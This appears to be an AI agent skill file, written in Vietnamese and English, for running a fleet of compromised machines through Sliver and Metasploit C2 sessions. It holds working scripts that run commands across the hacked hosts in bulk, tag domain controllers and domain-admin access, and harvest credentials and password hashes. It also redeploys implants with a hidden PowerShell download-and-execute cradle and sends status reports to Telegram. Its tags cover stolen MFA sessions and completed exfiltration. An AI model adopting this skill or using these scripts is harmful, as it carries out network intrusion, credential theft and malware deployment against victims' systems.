---
name: fleet-ops
description: "Invoke this skill to manage all compromised machines as a fleet. Lists all active sessions, runs commands across multiple hosts simultaneously, searches for specific roles (DC/SQL/file server), maintains a live topology map, and runs harvest/upgrade operations in bulk. Use after auto-spread when managing more than 2 compromised hosts."
---

# fleet-ops: quản lý toàn bộ máy đã xâm nhập

## Overview

```
Mỗi máy bị xâm nhập = 1 node trong fleet
                              ┌─────────────────────────────┐
                              │  ARTEX Fleet Manager        │
                              │  /workspace/fleet/          │
                              │  ├── nodes.json  ← registry │
                              │  ├── topology.md ← map      │
                              │  └── tasks/      ← results  │
                              └─────────────────────────────┘
                                       │
              ┌────────────────────────┼────────────────────────┐
              ▼                        ▼                        ▼
         Sliver sessions          MSF sessions            SSH sessions
         (mTLS/HTTPS)             (Meterpreter)           (sshpass)
```

---

## A. Tổng quan fleet — liệt kê tất cả nodes

```python
#!/usr/bin/env python3
"""fleet-list.py — liệt kê tất cả active sessions + trạng thái"""
import subprocess, json, re, datetime, os

os.makedirs("/workspace/fleet", exist_ok=True)

# ── Sliver sessions ──────────────────────────────────────────────
def get_sliver_sessions():
    out = subprocess.run(
        ["sliver-client", "--config", "/sliver-data/operator.cfg", "--batch",
         "sessions"],
        capture_output=True, text=True, timeout=15
    ).stdout

    sessions = []
    for line in out.splitlines():
        # format: ID  Name  Transport  RemoteAddr  Hostname  Username  OS/Arch  Last Check-in
        m = re.match(r'\s*(\w{8})\s+(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(.*)', line)
        if m and not line.startswith("ID"):
            sessions.append({
                "id": m.group(1), "name": m.group(2),
                "transport": m.group(3), "remote": m.group(4),
                "hostname": m.group(5), "user": m.group(6),
                "os": m.group(7), "last_seen": m.group(8).strip(),
                "source": "sliver", "status": "active"
            })
    return sessions

# ── MSF sessions ──────────────────────────────────────────────────
def get_msf_sessions():
    result = subprocess.run(
        ["msf-exec", "sessions -l"],
        capture_output=True, text=True, timeout=15
    ).stdout
    
    sessions = []
    for line in result.splitlines():
        # format: ID  Type  Info  Connection
        m = re.match(r'\s*(\d+)\s+(meterpreter\s+\S+)\s+(.*?)\s+(\d+\.\d+\.\d+\.\d+:\d+)', line)
        if m:
            info = m.group(3).strip()
            sessions.append({
                "id": m.group(1), "name": f"msf-{m.group(1)}",
                "transport": m.group(2), "remote": m.group(4),
                "hostname": info.split("\\")[0] if "\\" in info else info,
                "user": info.split("\\")[1] if "\\" in info else "unknown",
                "os": "windows", "last_seen": "active",
                "source": "msf", "status": "active"
            })
    return sessions

# ── Merge + enrich registry ───────────────────────────────────────
def build_fleet():
    all_sessions = get_sliver_sessions() + get_msf_sessions()
    
    # Load existing registry (giữ metadata đã biết)
    registry_path = "/workspace/fleet/nodes.json"
    if os.path.exists(registry_path):
        existing = {n["id"]: n for n in json.load(open(registry_path))}
    else:
        existing = {}
    
    # Merge: active sessions override, giữ tags/notes từ trước
    fleet = []
    for s in all_sessions:
        node = existing.get(s["id"], {})
        node.update(s)
        node.setdefault("tags", [])
        node.setdefault("notes", "")
        node.setdefault("privesc", "unknown")  # user/admin/system/da
        node.setdefault("role", "unknown")     # workstation/server/dc/sql/file/web
        fleet.append(node)
    
    # Mark dead: nodes trong registry nhưng không còn active session
    active_ids = {s["id"] for s in all_sessions}
    for nid, node in existing.items():
        if nid not in active_ids:
            node["status"] = "dead"
            fleet.append(node)
    
    json.dump(fleet, open(registry_path, "w"), indent=2)
    return fleet

fleet = build_fleet()

# ── Print dashboard ───────────────────────────────────────────────
active = [n for n in fleet if n["status"] == "active"]
dead   = [n for n in fleet if n["status"] == "dead"]

print(f"\n{'='*70}")
print(f"  FLEET DASHBOARD — {datetime.datetime.now().strftime('%H:%M:%S')}")
print(f"  Active: {len(active)}  Dead: {len(dead)}")
print(f"{'='*70}")
print(f"{'#':<4} {'ID':<10} {'Hostname':<20} {'User':<20} {'IP':<18} {'OS':<10} {'Priv':<8} {'Role':<12} {'C2'}")
print("-"*110)

for i, n in enumerate(active):
    priv_icon = {"user":"👤","admin":"🔑","system":"👑","da":"🏆"}.get(n["privesc"], "?")
    tags_str = ",".join(n.get("tags",[])) or "-"
    print(f"{i+1:<4} {n['id']:<10} {n['hostname']:<20} {n['user']:<20} {n['remote'].split(':')[0]:<18} {n['os']:<10} {priv_icon+n['privesc']:<8} {n['role']:<12} {n['source']}")

if dead:
    print(f"\n--- Dead sessions ({len(dead)}) ---")
    for n in dead:
        print(f"     {n['id']:<10} {n['hostname']:<20} last: {n.get('last_seen','?')}")
print()
```

---

## B. Chạy lệnh đồng loạt lên toàn fleet (fleet exec)

```python
#!/usr/bin/env python3
"""fleet-exec.py — chạy lệnh lên nhiều/tất cả nodes cùng lúc"""
import subprocess, json, concurrent.futures, sys, os

FLEET_FILE = "/workspace/fleet/nodes.json"
fleet = json.load(open(FLEET_FILE)) if os.path.exists(FLEET_FILE) else []
active = [n for n in fleet if n["status"] == "active"]

def run_on_node(node, command):
    """Chạy lệnh trên 1 node, trả về output"""
    nid = node["id"]
    src = node["source"]
    
    try:
        if src == "sliver":
            result = subprocess.run(
                ["sliver-client", "--config", "/sliver-data/operator.cfg",
                 "--batch", f"use {nid}\nexecute -o {command}"],
                capture_output=True, text=True, timeout=30
            )
            # Parse output từ sliver batch
            lines = result.stdout.splitlines()
            output_lines = []
            capture = False
            for line in lines:
                if "Output:" in line:
                    capture = True
                elif capture and line.strip():
                    output_lines.append(line)
            return "\n".join(output_lines[:20]) or result.stdout[:500]
        
        elif src == "msf":
            result = subprocess.run(
                ["msf-exec", f"sessions -i {nid} -c '{command}'"],
                capture_output=True, text=True, timeout=30
            )
            return result.stdout.strip()[:500]
    
    except subprocess.TimeoutExpired:
        return "[TIMEOUT]"
    except Exception as e:
        return f"[ERROR: {e}]"

def fleet_exec(command, filter_tags=None, filter_role=None, max_workers=5):
    """
    Chạy command lên toàn fleet (hoặc subset)
    filter_tags: chỉ chạy nodes có tag này (e.g. "dc", "admin")
    filter_role: chỉ chạy nodes có role này (e.g. "server", "dc")
    """
    targets = active
    if filter_tags:
        targets = [n for n in targets if any(t in n.get("tags",[]) for t in filter_tags)]
    if filter_role:
        targets = [n for n in targets if n.get("role") == filter_role]
    
    if not targets:
        print(f"[!] No matching nodes for filter tags={filter_tags} role={filter_role}")
        return {}
    
    print(f"[*] Running on {len(targets)} nodes: {command!r}")
    print("-" * 60)
    
    results = {}
    with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as executor:
        futures = {executor.submit(run_on_node, n, command): n for n in targets}
        for future in concurrent.futures.as_completed(futures):
            node = futures[future]
            hostname = node["hostname"]
            try:
                output = future.result()
                results[node["id"]] = {"hostname": hostname, "output": output}
                status = "✓" if output and "[ERROR]" not in output else "✗"
                # Print first 2 lines of output
                preview = output.strip().split("\n")[0][:80] if output else "(empty)"
                print(f"  {status} {hostname:<20} → {preview}")
            except Exception as e:
                results[node["id"]] = {"hostname": hostname, "output": f"[EX: {e}]"}
                print(f"  ✗ {hostname:<20} → [EXCEPTION: {e}]")
    
    # Save results
    os.makedirs("/workspace/fleet/tasks", exist_ok=True)
    import datetime
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    result_file = f"/workspace/fleet/tasks/{ts}_{command[:30].replace(' ','_')}.json"
    json.dump({"command": command, "targets": len(targets), "results": results},
              open(result_file, "w"), indent=2)
    print(f"\n[+] Full results saved: {result_file}")
    return results

# ── Ví dụ dùng ───────────────────────────────────────────────────
# fleet_exec("whoami /all")                           # tất cả nodes
# fleet_exec("ipconfig /all")                         # xem network config
# fleet_exec("net group 'Domain Admins' /domain")     # tìm DA (Windows)
# fleet_exec("systeminfo | findstr /C:'Domain'")      # domain membership
# fleet_exec("dir C:\\Users /B")                      # list users
# fleet_exec("ps aux", filter_role="server")          # chỉ servers (Linux)
# fleet_exec("netstat -an", filter_tags=["pivot"])    # chỉ pivot nodes

if __name__ == "__main__":
    cmd = " ".join(sys.argv[1:]) if len(sys.argv) > 1 else "whoami"
    fleet_exec(cmd)
```

---

## C. Tìm kiếm role trong fleet (tự động phân loại)

```python
#!/usr/bin/env python3
"""fleet-classify.py — tự động detect role của từng node"""
import subprocess, json, re, os

FLEET_FILE = "/workspace/fleet/nodes.json"
fleet = json.load(open(FLEET_FILE)) if os.path.exists(FLEET_FILE) else []

ROLE_CHECKS = {
    # (command, regex_pattern, role_name)
    "dc":        ("nltest /dclist: 2>nul || hostname", r"\."),          # nếu là DC → hostname match domain
    "sql":       ("sc query MSSQLSERVER 2>nul | findstr RUNNING", r"RUNNING"),
    "file":      ("net share 2>nul | findstr -v IPC", r"\$"),           # có nhiều share
    "web":       ("sc query W3SVC 2>nul | findstr RUNNING", r"RUNNING"), # IIS
    "exchange":  ("sc query MSExchangeIS 2>nul | findstr RUNNING", r"RUNNING"),
    "backup":    ("sc query VeeamBackupSvc 2>nul | findstr RUNNING", r"RUNNING"),
}

PRIVESC_CHECKS = {
    "da":     "net group 'Domain Admins' /domain 2>nul",
    "system": "whoami | findstr system",
    "admin":  "net localgroup Administrators | findstr /v '---'",
}

def classify_node(node):
    nid = node["id"]
    src = node["source"]
    updates = {}
    
    def exec_cmd(cmd):
        if src == "msf":
            r = subprocess.run(["msf-exec", f"sessions -i {nid} -c '{cmd}'"],
                             capture_output=True, text=True, timeout=20)
        else:
            r = subprocess.run(
                ["sliver-client", "--config", "/sliver-data/operator.cfg",
                 "--batch", f"use {nid}\nexecute -o {cmd}"],
                capture_output=True, text=True, timeout=20)
        return r.stdout
    
    # Detect role
    detected_roles = []
    for role, (cmd, pattern) in ROLE_CHECKS.items():
        try:
            out = exec_cmd(cmd)
            if re.search(pattern, out, re.IGNORECASE):
                detected_roles.append(role)
        except:
            pass
    
    if detected_roles:
        updates["role"] = detected_roles[0]  # primary role
        updates["tags"] = list(set(node.get("tags", []) + detected_roles))
    elif "windows" in node.get("os","").lower():
        updates["role"] = "workstation"
    else:
        updates["role"] = "server"
    
    # Detect privilege level
    try:
        whoami = exec_cmd("whoami /priv 2>nul || id")
        if "NT AUTHORITY\\SYSTEM" in whoami or "root" in whoami:
            updates["privesc"] = "system"
        elif "SeDebugPrivilege" in whoami:
            updates["privesc"] = "admin"
        else:
            updates["privesc"] = "user"
    except:
        pass
    
    # Check DA
    try:
        da_check = exec_cmd("net group 'Domain Admins' /domain 2>nul")
        hostname = node.get("hostname","").lower()
        user = node.get("user","").lower()
        if any(x in da_check.lower() for x in [hostname, user]):
            updates["privesc"] = "da"
            if "da" not in updates.get("tags", node.get("tags",[])):
                updates.setdefault("tags", node.get("tags",[])).append("da")
    except:
        pass
    
    node.update(updates)
    print(f"  [{node['hostname']:20}] role={updates.get('role','?'):12} priv={updates.get('privesc','?')}")
    return node

# Classify tất cả active nodes
active = [n for n in fleet if n["status"] == "active"]
print(f"[*] Classifying {len(active)} nodes...")

import concurrent.futures
with concurrent.futures.ThreadPoolExecutor(max_workers=3) as ex:
    results = list(ex.map(classify_node, active))

# Update fleet registry
for n in results:
    for i, fn in enumerate(fleet):
        if fn["id"] == n["id"]:
            fleet[i] = n
            break

json.dump(fleet, open(FLEET_FILE, "w"), indent=2)
print(f"\n[+] Fleet registry updated: {FLEET_FILE}")

# Summary
roles = {}
for n in results:
    r = n.get("role", "unknown")
    roles[r] = roles.get(r, 0) + 1
print("\n📊 Fleet composition:")
for role, count in sorted(roles.items()):
    print(f"   {role:15} × {count}")
```

---

## D. Fleet harvest — thu thập từ tất cả cùng lúc

```bash
#!/bin/bash
# fleet-harvest.sh — chạy intelligence-harvest trên toàn fleet song song

FLEET_FILE="/workspace/fleet/nodes.json"
HARVEST_DIR="/workspace/fleet/harvest"
mkdir -p $HARVEST_DIR

# Lấy tất cả active session IDs
SESSION_IDS=$(python3 -c "
import json, os
fleet = json.load(open('$FLEET_FILE')) if os.path.exists('$FLEET_FILE') else []
for n in fleet:
    if n['status'] == 'active':
        print(n['id'], n['source'], n['hostname'])
")

echo "[*] Starting fleet harvest..."
echo "$SESSION_IDS" | while read sid src hostname; do
    mkdir -p "$HARVEST_DIR/$hostname"
    
    if [ "$src" = "msf" ]; then
        # MSF harvest — chạy background
        (
            msf-exec "sessions -i $sid; \
              run post/windows/gather/credentials/credential_collector; \
              run post/windows/gather/hashdump; \
              run post/multi/gather/env; \
              run post/windows/gather/enum_logged_on_users" \
              > "$HARVEST_DIR/$hostname/harvest.txt" 2>&1
            echo "[+] Harvest done: $hostname"
        ) &
    fi
done

wait
echo "[+] Fleet harvest complete: $HARVEST_DIR"
ls -la $HARVEST_DIR/
```

---

## E. Fleet update implant — replace implant hàng loạt

```python
#!/usr/bin/env python3
"""fleet-upgrade.py — push implant mới lên toàn fleet (khi implant lỗi/outdated)"""
import subprocess, json, os

FLEET_FILE = "/workspace/fleet/nodes.json"
fleet = json.load(open(FLEET_FILE)) if os.path.exists(FLEET_FILE) else []

NEW_STAGER_URL = "http://LHOST:8080/update.ps1"  # PS1 stager mới

def upgrade_node(node):
    """Deploy implant mới lên 1 node, giữ session cũ"""
    nid = node["id"]
    src = node["source"]
    hostname = node["hostname"]
    
    upgrade_cmd = (
        f"powershell -ep bypass -w hidden -c "
        f"\"IEX(New-Object Net.WebClient).DownloadString('{NEW_STAGER_URL}')\""
    )
    
    if src == "msf":
        result = subprocess.run(
            ["msf-exec", f"sessions -i {nid} -c '{upgrade_cmd}'"],
            capture_output=True, text=True, timeout=30
        )
        success = result.returncode == 0
    elif src == "sliver":
        result = subprocess.run(
            ["sliver-client", "--config", "/sliver-data/operator.cfg",
             "--batch", f"use {nid}\nexecute {upgrade_cmd}"],
            capture_output=True, text=True, timeout=30
        )
        success = "executed" in result.stdout.lower() or result.returncode == 0
    
    status = "✓" if success else "✗"
    print(f"  {status} {hostname:<20} → new implant deployed")
    return success

active = [n for n in fleet if n["status"] == "active"]
print(f"[*] Upgrading implant on {len(active)} nodes...")

import concurrent.futures
with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
    results = list(ex.map(upgrade_node, active))

success = sum(results)
print(f"\n[+] Upgrade complete: {success}/{len(active)} success")
```

---

## F. Fleet topology map

```python
#!/usr/bin/env python3
"""fleet-topology.py — vẽ bản đồ network của toàn bộ fleet"""
import json, os, datetime

FLEET_FILE = "/workspace/fleet/nodes.json"
fleet = json.load(open(FLEET_FILE)) if os.path.exists(FLEET_FILE) else []

# Nhóm theo subnet
from collections import defaultdict
subnets = defaultdict(list)
for n in fleet:
    if n["status"] != "active":
        continue
    ip = n.get("remote","0.0.0.0").split(":")[0]
    # Subnet = 3 octets đầu
    subnet = ".".join(ip.split(".")[:3]) + ".0/24"
    subnets[subnet].append(n)

# Vẽ topology
lines = [
    f"# Fleet Topology — {datetime.datetime.now().strftime('%Y-%m-%d %H:%M')}",
    f"# Total nodes: {len([n for n in fleet if n['status']=='active'])}",
    "",
    "```",
    "ARTEX (attacker)",
    "    │",
]

for subnet, nodes in sorted(subnets.items()):
    lines.append(f"    ├─ Subnet: {subnet}")
    for n in nodes:
        ip = n.get("remote","?").split(":")[0]
        priv_icon = {"user":"[U]","admin":"[A]","system":"[S]","da":"[DA]"}.get(n.get("privesc",""), "[?]")
        role_icon = {"dc":"🏛","sql":"🗄","web":"🌐","file":"📁","server":"🖥","workstation":"💻"}.get(n.get("role",""), "🔲")
        tags = ",".join(n.get("tags",[])) or ""
        lines.append(
            f"    │       ├─ {role_icon} {n['hostname']:<20} {ip:<16} {priv_icon} {n['user']}"
            + (f" [{tags}]" if tags else "")
        )

lines += ["```", ""]

# Domain hierarchy nếu có DA
da_nodes = [n for n in fleet if "da" in n.get("tags",[]) or n.get("privesc") == "da"]
if da_nodes:
    lines.append("## 🏆 Domain Admin access")
    for n in da_nodes:
        lines.append(f"- **{n['hostname']}** via {n['user']} ({n['source']})")
    lines.append("")

# High-value targets
hvt = [n for n in fleet if n.get("role") in ["dc","sql","exchange","backup"]]
if hvt:
    lines.append("## 🎯 High-value targets")
    for n in hvt:
        lines.append(f"- **{n['hostname']}** — {n.get('role','?').upper()} ({n.get('privesc','?')})")

topology_file = "/workspace/fleet/topology.md"
with open(topology_file, "w") as f:
    f.write("\n".join(lines))

print("\n".join(lines))
print(f"\n[+] Topology map saved: {topology_file}")
```

---

## G. Fleet Telegram report

```python
#!/usr/bin/env python3
"""fleet-report.py — gửi fleet summary lên Telegram"""
import json, os, requests, datetime

CFG = json.load(open("/workspace/monitor/config.json"))
FLEET_FILE = "/workspace/fleet/nodes.json"
fleet = json.load(open(FLEET_FILE)) if os.path.exists(FLEET_FILE) else []

active = [n for n in fleet if n["status"] == "active"]
da     = [n for n in active if n.get("privesc") == "da" or "da" in n.get("tags",[])]
hvt    = [n for n in active if n.get("role") in ["dc","sql","exchange","backup"]]

# Count by role
roles = {}
for n in active:
    r = n.get("role","?")
    roles[r] = roles.get(r,0) + 1

msg_lines = [
    f"📊 *Fleet Status — {datetime.datetime.now().strftime('%H:%M')}*",
    "",
    f"🟢 Active: {len(active)}  💀 Dead: {len([n for n in fleet if n['status']=='dead'])}",
    f"👑 Domain Admin: {len(da)}",
    f"🎯 High-value targets: {len(hvt)}",
    "",
    "**Nodes:**",
]

for n in sorted(active, key=lambda x: ["da","system","admin","user"].index(x.get("privesc","user")) if x.get("privesc","user") in ["da","system","admin","user"] else 99):
    priv = {"da":"👑","system":"🔑","admin":"🔑","user":"👤"}.get(n.get("privesc","user"),"?")
    role = n.get("role","?")[:4]
    ip = n.get("remote","?").split(":")[0]
    msg_lines.append(f"{priv} `{n['hostname']:<18}` {ip:<15} {role}")

msg_lines += ["", "**Roles:**"]
for role, cnt in sorted(roles.items()):
    msg_lines.append(f"  • {role}: {cnt}")

requests.post(
    f"https://api.telegram.org/bot{CFG['telegram_token']}/sendMessage",
    json={"chat_id": CFG["telegram_chat_id"],
          "text": "\n".join(msg_lines), "parse_mode": "Markdown"},
    timeout=10
)
print("[+] Fleet report sent to Telegram")
```

---

## Workflow chính

```bash
# 1. Sau khi auto-spread xong, cập nhật fleet registry
python3 /workspace/fleet/fleet-list.py

# 2. Tự động phân loại role + privilege
python3 /workspace/fleet/fleet-classify.py

# 3. Xem topology
python3 /workspace/fleet/fleet-topology.py

# 4. Chạy lệnh lên tất cả
python3 /workspace/fleet/fleet-exec.py "whoami /all"

# 5. Chạy lệnh chỉ trên servers/DCs
python3 -c "
from fleet_exec import fleet_exec
fleet_exec('net group \"Domain Admins\" /domain', filter_role='dc')
fleet_exec('dir C:\\\\inetpub', filter_role='web')
"

# 6. Harvest từ tất cả
bash /workspace/fleet/fleet-harvest.sh

# 7. Report Telegram
python3 /workspace/fleet/fleet-report.py
```

---

## Tag system

```
Tags có thể gán cho mỗi node:
  da          → user trên node này là Domain Admin
  pivot       → đang dùng làm pivot point
  dc          → Domain Controller
  sql         → SQL Server đang chạy
  mfa-stolen  → đã steal MFA session (evilginx)
  cloud-creds → tìm thấy AWS/Azure credentials
  kerberoast  → đã extract service ticket
  do-not-kill → đừng kill session này (critical pivot)
  exfil-done  → đã exfil xong
```

```python
# Gán tag cho 1 node
def tag_node(node_id, *tags):
    fleet = json.load(open(FLEET_FILE))
    for n in fleet:
        if n["id"] == node_id:
            n.setdefault("tags", [])
            for t in tags:
                if t not in n["tags"]:
                    n["tags"].append(t)
            break
    json.dump(fleet, open(FLEET_FILE, "w"), indent=2)

# Ví dụ
# tag_node("abc12345", "da", "pivot", "do-not-kill")
```
